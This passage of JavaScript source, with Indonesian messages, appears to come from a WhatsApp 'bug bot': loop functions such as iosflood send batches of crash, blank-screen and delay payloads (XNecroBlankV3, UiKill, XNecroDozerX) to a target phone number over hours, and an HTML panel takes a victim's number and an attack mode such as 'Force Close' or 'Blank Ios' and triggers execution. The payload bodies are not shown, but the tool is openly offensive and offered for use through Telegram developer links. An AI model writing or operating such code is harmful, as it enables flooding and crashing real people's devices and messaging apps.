    if (Date.now() - startTime >= totalDurationMs || batch > maxBatches) {
      console.log(`✓ Selesai! Total batch terkirim: ${batch - 1}`);
      return;
    }

    try {
      if (count < 2) {
        await Promise.all([
          
            XNecroBlankV3(X),
            await sleep(3500),
            blankk(sock, X),
            await sleep(3500),
            XNecroDozerX(X, true)
        ]);
        console.log(chalk.yellow(`
┌────────────────────────┐
│ ${count + 1}/1 blankios 📟
└────────────────────────┘
  `));
        count++;
        setTimeout(sendNext, 3500);
      } else {
        console.log(chalk.green(`👀 Succes Send Bugs to ${X} (Batch ${batch})`));
        if (batch < maxBatches) {
          console.log(chalk.yellow(`( Grade X-SILENT 🍂 777 ).`));
          count = 0;
          batch++;
          setTimeout(sendNext, 300000);
        } else {
          console.log(chalk.blue(`( Done ) ${maxBatches} batch.`));
        }
      }
    } catch (error) {
      console.error(`✗ Error saat mengirim: ${error.message}`);
      setTimeout(sendNext, 700);
    }
  };
  sendNext();
}



async function iosflood(durationHours, X) {
  const totalDurationMs = durationHours * 3600000;
  const startTime = Date.now();
  let count = 0;
  let batch = 1;
  const maxBatches = 5;

  const sendNext = async () => {
    if (Date.now() - startTime >= totalDurationMs || batch > maxBatches) {
      console.log(`✓ Selesai! Total batch terkirim: ${batch - 1}`);
      return;
    }

    try {
      if (count < 2) {
        await Promise.all([
          UiKill(X),
            await sleep(4500),
            XNecroDelayHard(X),
            await sleep(4500),
            XNecroBlankV3(X),
            await sleep(3500),
            delayinvisible(X),
            await sleep(3500),
            blankk(sock, X),
            await sleep(3500),
            XNecroDozerX(X, true)
        ]);
        console.log(chalk.yellow(`
┌────────────────────────┐
│ ${count + 1}/400 IOS🕊️
└────────────────────────┘
  `));
        count++;
        setTimeout(sendNext, 700);
      } else {
        console.log(chalk.green(`👀 Succes Send Bugs to ${X} (Batch ${batch})`));
        if (batch < maxBatches) {
          console.log(chalk.yellow(`( Grade X-SILENT 🍂 777 ).`));
          count = 0;
          batch++;
          setTimeout(sendNext, 300000);
        } else {
          console.log(chalk.blue(`( Done ) ${maxBatches} batch.`));
        }
      }
    } catch (error) {
      console.error(`✗ Error saat mengirim: ${error.message}`);
      setTimeout(sendNext, 700);
    }
  };
  sendNext();
}

// ==================== HTML EXECUTION ==================== //
const executionPage = (
  status = "🟥 Ready",
  detail = {},
  isForm = true,
  userInfo = {},
  message = "",
  mode = ""
) => {
  const { username, expired } = userInfo;
  const formattedTime = expired
    ? new Date(expired).toLocaleString("id-ID", {
        timeZone: "Asia/Jakarta",
        year: "2-digit",
        month: "2-digit",
        day: "2-digit",
        hour: "2-digit",
        minute: "2-digit",
      })
    : "-";

  return `<!doctype html>
<html lang="id">
<head>
  <meta charset="utf-8" />
  <meta name="viewport" content="width=device-width,initial-scale=1" />
  <title>Web-Api</title>

  <!-- Fonts & Icons -->
  <link href="https://fonts.googleapis.com/css2?family=Orbitron:wght@600&family=Inter:wght@300;500;700&display=swap" rel="stylesheet">
  <link href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css" rel="stylesheet">

  <style>
    :root {
      --neon: #00ffd1;
      --panel: rgba(255,255,255,0.08);
      --text: #eafcff;
      --muted: rgba(255,255,255,0.6);
    }

    * { margin:0; padding:0; box-sizing:border-box; }
    body {
      font-family: Inter, sans-serif;
      background: url("https://files.catbox.moe/ckm7cl.jpg") no-repeat center/cover fixed;
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 20px;
      text-align: center;
      color: var(--text);
      position: relative;
      overflow-x: hidden;
    }
    body::before {
      content:"";
      position:absolute; inset:0;
      background: rgba(0,0,0,0.65);
      backdrop-filter: blur(8px);
      z-index:0;
    }
    body > * { position: relative; z-index:1; }

    /* Logo */
    .logo {
      width: 160px; height: 160px;
      border-radius: 20px;
      overflow: hidden;
      box-shadow: 0 0 20px rgba(0,255,209,0.4);
      margin-bottom: 20px;
    }
    .logo img { width:100%; height:100%; object-fit:cover; }

    h1 {
      font-family: "Orbitron", sans-serif;
      font-size: 26px;
      margin-bottom: 22px;
      color: var(--neon);
      text-shadow: 0 0 10px rgba(0,255,209,.6);
    }

    /* Form */
    .form {
      display: flex;
      flex-direction: column;
      gap: 14px;
      width: 100%;
      max-width: 400px;
    }
    input, select {
      width: 100%;
      padding: 14px 16px;
      border-radius: 14px;
      border: 1px solid rgba(255,255,255,0.15);
      background: var(--panel);
      color: var(--text);
      font-size: 15px;
      outline: none;
      transition: 0.3s;
    }
    input:focus, select:focus {
      border-color: var(--neon);
      box-shadow: 0 0 14px rgba(0,255,209,0.4);
    }

    /* Button */
    .btn {
      margin-top: 10px;
      padding: 14px;
      border: none;
      border-radius: 30px;
      background: linear-gradient(90deg,var(--neon),#4afee0);
      color: #001;
      font-weight: 700;
      cursor: pointer;
      box-shadow: 0 0 18px rgba(0,255,209,.5);
      transition: 0.3s;
    }
    .btn:hover { transform: scale(1.05); box-shadow: 0 0 28px var(--neon); }
    .btn:disabled { background: #333; color:#888; box-shadow:none; cursor:not-allowed; }

    /* Footer */
    .footer { margin-top: 30px; font-size: 14px; text-align:center; }
    .footer a {
      display:inline-block;
      margin: 6px;
      padding: 8px 16px;
      border-radius: 8px;
      background: rgba(0,255,209,0.15);
      color: var(--text);
      text-decoration: none;
      font-size: 13px;
      transition: 0.3s;
    }
    .footer a:hover { background: rgba(0,255,209,0.3); }
  </style>
</head>
<body>

  <!-- Logo -->
  <div class="logo">
    <img src="https://files.catbox.moe/ckm7cl.jpg" alt="Logo">
  </div>

  <!-- Heading -->
  <h1>Version 2 ( BETA )</h1>

  <!-- Form -->
  <div class="form">
    <input type="text" id="numberInput" placeholder="Masukkan nomor target. contoh: +628xxxxxxx" />
    <select id="modeSelect">
      <option value="" disabled selected>-- Pilih Mode --</option>
      <option value="delay">Delay Hard</option>
      <option value="medium">Blank Ios</option>
      <option value="blank-ios">IOS DELAY</option>
      <option value="blank">Blank Andro</option>
      <option value="fc">Force Close</option>
    </select>
    <button id="executeBtn" class="btn"><i class="fas fa-bolt"></i> EXECUTE</button>
  </div>

  <!-- Footer -->
  <div class="footer">
    <a href="https://t.me/informationsotecx" target="_blank"><i class="fas fa-bell"></i> Information</a>
    <a href="https://t.me/Shivcodee" target="_blank"><i class="fab fa-telegram"></i> Developer</a>
    <a href="/logout"><i class="fas fa-sign-out-alt"></i> Logout</a>
  </div>

  <script>
  const inputField = document.getElementById('numberInput');
  const modeSelect = document.getElementById('modeSelect');
  const executeBtn = document.getElementById('executeBtn');

  executeBtn.addEventListener('click', () => {
    const number = inputField.value.trim().replace(/\s+/g, '');
    const selectedMode = modeSelect.value;
    // langsung eksekusi tanpa cek disable
    window.location.href = '/execution?mode=' + selectedMode + '&target=' + encodeURIComponent(number);
  });
</script>
</body>
</html>`;
};